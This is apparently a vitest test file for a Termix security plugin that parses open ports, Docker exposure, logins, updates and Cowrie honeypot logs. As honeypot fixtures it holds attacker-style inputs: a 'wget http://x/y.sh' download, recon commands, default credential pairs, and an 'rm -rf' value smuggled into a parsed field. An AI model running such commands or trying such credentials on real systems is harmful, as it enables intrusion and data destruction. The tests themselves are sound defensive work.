/*!
 * Doorman, a Termix plugin. Copyright (C) 2026 NurPanic.
 * https://github.com/panic-Patrick/termix-plugin-doorman
 * SPDX-License-Identifier: GPL-3.0-only
 * Licensed under the GNU GPL version 3 with additional terms under section 7
 * (author attribution). See LICENSE and NOTICE. Keep this notice.
 */
import { describe, expect, it } from "vitest";
import {
  parseCollectOutput,
  parseDockerPorts,
  parsePotLine,
  parseWhoLine,
  procSocket,
  splitSocket,
} from "../../src/backend/parse.js";
import {
  buildExposure,
  reachOf,
  riskOf,
  riskyKeys,
} from "../../src/backend/exposure.js";
import {
  createNoise,
  parseScannerList,
  SCANNER_ASNS,
} from "../../src/backend/noise.js";
import { addToBook } from "../../src/backend/calendar.js";
import {
  isTargeted,
  serviceGroups,
  splitCredentials,
} from "../../src/shared/types.js";

const NOW = Date.UTC(2026, 11, 12, 13, 30);

describe("listening ports", () => {
  it("reads ss addresses in all their forms", () => {
    expect(splitSocket("0.0.0.0:22")).toEqual({ address: "*", port: 22 });
    expect(splitSocket("[::]:443")).toEqual({ address: "*", port: 443 });
    expect(splitSocket("*:80")).toEqual({ address: "*", port: 80 });
    expect(splitSocket("127.0.0.53%lo:53")).toEqual({
      address: "127.0.0.53",
      port: 53,
    });
    expect(splitSocket("[::1]:631")).toEqual({ address: "::1", port: 631 });
    expect(splitSocket("5.9.10.11:8080")).toEqual({
      address: "5.9.10.11",
      port: 8080,
    });
    expect(splitSocket("nonsense")).toBeNull();
    expect(splitSocket("1.2.3.4:99999")).toBeNull();
  });

  it("reads /proc/net/tcp addresses", () => {
    expect(procSocket("00000000:0016")).toEqual({ address: "*", port: 22 });
    expect(procSocket("0100007F:18EB")).toEqual({
      address: "127.0.0.1",
      port: 6379,
    });
    expect(procSocket("00000000000000000000000000000000:01BB")).toEqual({
      address: "*",
      port: 443,
    });
    expect(procSocket("00000000000000000000000001000000:0277")).toEqual({
      address: "::1",
      port: 631,
    });
  });

  it("reads the ports Docker publishes", () => {
    expect(
      parseDockerPorts(
        "db",
        "0.0.0.0:27017->27017/tcp, :::27017->27017/tcp, 127.0.0.1:6379->6379/tcp, 9000/tcp",
      ),
    ).toEqual([
      { container: "db", address: "*", port: 27017, proto: "tcp" },
      { container: "db", address: "127.0.0.1", port: 6379, proto: "tcp" },
    ]);
    expect(
      parseDockerPorts(
        "dns",
        "[::]:53->53/udp, 0.0.0.0:8000-8002->8000-8002/tcp",
      ),
    ).toHaveLength(4);
  });

  it("says how far an address reaches and how risky a port is", () => {
    expect(reachOf("*")).toBe("all");
    expect(reachOf("127.0.0.1")).toBe("local");
    expect(reachOf("::1")).toBe("local");
    expect(reachOf("10.0.0.2")).toBe("private");
    expect(reachOf("172.17.0.1")).toBe("private");
    expect(reachOf("5.9.10.11")).toBe("public");
    expect(riskOf("tcp", 6379)).toEqual({ service: "Redis", level: "high" });
    expect(riskOf("tcp", 2375).level).toBe("high");
    expect(riskOf("tcp", 22)).toEqual({ service: "SSH", level: null });
    expect(riskOf("tcp", 40123)).toEqual({ service: null, level: null });
  });

  it("finds risky open ports and Docker ports past the firewall", () => {
    const out = parseCollectOutput(
      [
        `AG:NOW ${Math.floor(NOW / 1000)}`,
        "AG:PORTS ss",
        "AG:LISTEN tcp 0.0.0.0:22 sshd",
        "AG:LISTEN tcp [::]:22 sshd",
        "AG:LISTEN tcp 0.0.0.0:6379 redis-server",
        "AG:LISTEN tcp 127.0.0.1:5432 postgres",
        "AG:LISTEN tcp 0.0.0.0:27017 docker-proxy",
        "AG:LISTEN tcp 0.0.0.0:443 docker-proxy",
        "AG:LISTEN udp 127.0.0.53%lo:53 systemd-resolve",
        "AG:FW ufw=active firewalld=none",
        "AG:DOCKERPS",
        "AG:DPORT db|0.0.0.0:27017->27017/tcp, :::27017->27017/tcp",
        "AG:DPORT proxy|0.0.0.0:443->443/tcp",
        "AG:DOCKERUSER 0",
      ].join("\n"),
      NOW,
    );
    const e = buildExposure(out, NOW)!;
    expect(e.firewall).toBe("ufw");
    expect(e.internal).toBe(2);
    // The riskiest first: past the firewall before merely open.
    expect(e.ports.map((p) => `${p.proto}/${p.port}`)).toEqual([
      "tcp/27017",
      "tcp/6379",
      "tcp/22",
      "tcp/443",
    ]);
    const mongo = e.ports.find((p) => p.port === 27017)!;
    expect(mongo).toMatchObject({
      container: "db",
      service: "MongoDB",
      level: "high",
      bypass: true,
    });
    // Web ports are meant to be public, even through Docker.
    expect(e.ports.find((p) => p.port === 443)!.bypass).toBe(false);
    expect(e.ports.find((p) => p.port === 6379)!.process).toBe("redis-server");
    expect(riskyKeys(e)).toEqual(["tcp/27017+docker", "tcp/6379"]);

    // A DOCKER-USER rule that filters means Docker is handled.
    const filtered = buildExposure({ ...out, dockerUser: 2 }, NOW)!;
    expect(filtered.ports.find((p) => p.port === 27017)!.bypass).toBe(false);
    // Without a firewall there is nothing to get past.
    const open = buildExposure(
      { ...out, firewall: { ufw: "inactive", firewalld: "none" } },
      NOW,
    )!;
    expect(open.firewall).toBeNull();
    expect(open.ports.some((p) => p.bypass)).toBe(false);
  });

  it("knows nothing from an older script", () => {
    expect(buildExposure(parseCollectOutput("AG:NOW 1", NOW), NOW)).toBeNull();
  });
});

describe("who is logged in", () => {
  it("reads who in both time formats", () => {
    expect(
      parseWhoLine(
        "patrick  pts/0        2026-12-12 13:00 (203.0.113.50)",
        NOW,
        60,
      ),
    ).toEqual({
      user: "patrick",
      tty: "pts/0",
      from: "203.0.113.50",
      since: Date.UTC(2026, 11, 12, 12, 0),
    });
    expect(parseWhoLine("root     tty1         Dec 12 09:15", NOW, 0)).toEqual({
      user: "root",
      tty: "tty1",
      from: null,
      since: Date.UTC(2026, 11, 12, 9, 15),
    });
    // A December login seen in January is from last year.
    expect(
      parseWhoLine(
        "root pts/1 Dec 31 23:00 (host.example.com)",
        Date.UTC(2027, 0, 2),
        0,
      ),
    ).toMatchObject({
      from: "host.example.com",
      since: Date.UTC(2026, 11, 31, 23, 0),
    });
    expect(
      parseWhoLine("root pts/2 2026-12-12 13:00 (:0)", NOW, 0)!.from,
    ).toBeNull();
    expect(parseWhoLine("garbage", NOW, 0)).toBeNull();
  });
});

describe("updates", () => {
  it("reads what the package manager said", () => {
    const out = parseCollectOutput(
      ["AG:NOW 1", "AG:UPD apt 12 3 1 0 1765500000"].join("\n"),
      NOW,
    );
    expect(out.updates).toEqual({
      manager: "apt",
      total: 12,
      security: 3,
      auto: true,
      reboot: false,
      listsAt: 1_765_500_000_000,
    });
    expect(parseCollectOutput("AG:UPD pacman 4 - - - -", NOW).updates).toEqual({
      manager: "pacman",
      total: 4,
      security: null,
      auto: null,
      reboot: null,
      listsAt: null,
    });
    expect(parseCollectOutput("AG:UPD rm -rf", NOW).updates).toBeNull();
  });
});

describe("honeypot", () => {
  it("reads Cowrie's JSON log", () => {
    expect(
      parsePotLine(
        '{"eventid":"cowrie.login.failed","username":"root","password":"123456","src_ip":"1.0.1.1","timestamp":"2026-12-12T10:00:00.123456Z","session":"a1"}',
        null,
      ),
    ).toEqual({
      at: Date.UTC(2026, 11, 12, 10, 0, 0, 123),
      ip: "1.0.1.1",
      kind: "honeypot",
      detail: "root\t123456",
      source: "pot:cowrie",
      count: 1,
    });
    expect(
      parsePotLine(
        '{"eventid":"cowrie.command.input","input":"uname -a; cat /proc/cpuinfo","src_ip":"1.0.1.1","timestamp":"2026-12-12T10:00:05Z"}',
        null,
      ),
    ).toMatchObject({ kind: "command", detail: "uname -a; cat /proc/cpuinfo" });
    expect(
      parsePotLine(
        '{"eventid":"cowrie.session.connect","src_ip":"1.0.1.1","timestamp":"2026-12-12T10:00:00Z"}',
        null,
      ),
    ).toBeNull();
    expect(parsePotLine("{not json", null)).toBeNull();
  });

  it("reads the text log Cowrie prints in Docker", () => {
    const at = Date.UTC(2026, 11, 12, 10, 0);
    expect(
      parsePotLine(
        "2026-12-12T10:00:00+0000 [HoneyPotSSHTransport,12,45.155.205.1] login attempt [b'admin'/b'admin123'] failed",
        at,
      ),
    ).toMatchObject({
      ip: "45.155.205.1",
      kind: "honeypot",
      detail: "admin\tadmin123",
    });
    expect(
      parsePotLine(
        "[HoneyPotSSHTransport,3,1.0.1.1] login attempt [root/pass/word] succeeded",
        at,
      ),
    ).toMatchObject({ detail: "root\tpass/word" });
    expect(
      parsePotLine(
        "[CowrieTelnetTransport,7,1.0.1.1] CMD: wget http://x/y.sh",
        at,
      ),
    ).toMatchObject({ kind: "command", detail: "wget http://x/y.sh" });
    expect(
      parsePotLine(
        "2026-12-12T10:00:00+0000 [HoneyPotSSHTransport,12,1.0.1.1] login attempt [root/x] failed",
        null,
      )!.at,
    ).toBe(at);
    expect(parsePotLine("[cowrie.ssh.factory] New connection", at)).toBeNull();
  });

  it("splits a honeypot login back into user and password", () => {
    expect(splitCredentials("root\t123456")).toEqual({
      user: "root",
      password: "123456",
    });
    expect(splitCredentials("root")).toEqual({ user: "root", password: "" });
  });

  it("reads honeypot sections of the collect output", () => {
    const out = parseCollectOutput(
      [
        `AG:NOW ${Math.floor(NOW / 1000)}`,
        "AG:SRC pot docker cowrie",
        "2026-12-12T10:00:01.000000000Z 2026-12-12T10:00:01+0000 [HoneyPotSSHTransport,1,1.0.1.1] login attempt [b'root'/b'root'] failed",
        "AG:SRC pot file cowrie",
        '{"eventid":"cowrie.command.input","input":"id","src_ip":"1.0.1.1","timestamp":"2026-12-12T10:00:05Z"}',
      ].join("\n"),
      NOW,
    );
    expect(out.sources).toEqual(["honeypot: cowrie", "honeypot: cowrie"]);
    expect(out.events.map((e) => [e.kind, e.detail, e.window])).toEqual([
      ["honeypot", "root\troot", "time"],
      ["command", "id", "offset"],
    ]);
  });
});

describe("targeted attacks", () => {
  it("counts the services an address tried", () => {
    expect(serviceGroups(["password", "http", "probe", "firewall"])).toEqual([
      "ssh",
      "web",
    ]);
    expect(serviceGroups(["probe", "firewall", "tarpit", "honeypot"])).toEqual(
      [],
    );
    expect(isTargeted(["invalid", "mail"], null)).toBe(true);
    expect(isTargeted(["invalid", "mail"], "Censys")).toBe(false);
    expect(isTargeted(["invalid", "preauth"], null)).toBe(false);
  });
});

describe("known scanners", () => {
  const table = {
    lookup: (ip: { text: string }) =>
      ip.text.startsWith("162.142.125.")
        ? { asn: 398324, name: "CENSYS-ARIN-01" }
        : ip.text.startsWith("11.0.0.")
          ? { asn: 64500, name: "EXAMPLE" }
          : null,
  };

  it("knows the big ones by their networks", () => {
    expect(SCANNER_ASNS[398324]).toBe("Censys");
    const noise = createNoise(
      () => table as never,
      () => parseScannerList(""),
    );
    expect(noise.scanner("162.142.125.10")).toBe("Censys");
    expect(noise.scanner("1.0.1.1")).toBeNull();
    expect(noise.scanner("10.0.0.1")).toBeNull();
  });

  it("takes more from the setting", () => {
    const list = parseScannerList(
      "AS64500 Example scan\n198.51.100.0/24 Stretchoid\n203.0.113.9\nnonsense",
    );
    expect(list.asns.get(64500)).toBe("Example scan");
    expect(list.nets).toHaveLength(2);
    const noise = createNoise(
      () => table as never,
      () => list,
    );
    expect(noise.scanner("11.0.0.7")).toBe("Example scan");
    expect(noise.scanner("1.0.1.1")).toBeNull();
  });
});

describe("year view", () => {
  it("counts attempts by day and forgets days past the limit", () => {
    const day = 86_400_000;
    const today = NOW - (NOW % day);
    const book = addToBook(
      { since: today - 500 * day, days: { [String(today - 450 * day)]: 9 } },
      [
        { at: NOW, count: 3, kind: "password" },
        { at: NOW - 1000, count: 2, kind: "http" },
        { at: NOW, count: 5, kind: "login" },
        { at: NOW, count: 4, kind: "command" },
        { at: NOW - day, count: 1, kind: "honeypot" },
      ],
      NOW,
    );
    expect(book.days).toEqual({
      [String(today)]: 5,
      [String(today - day)]: 1,
    });
  });
});
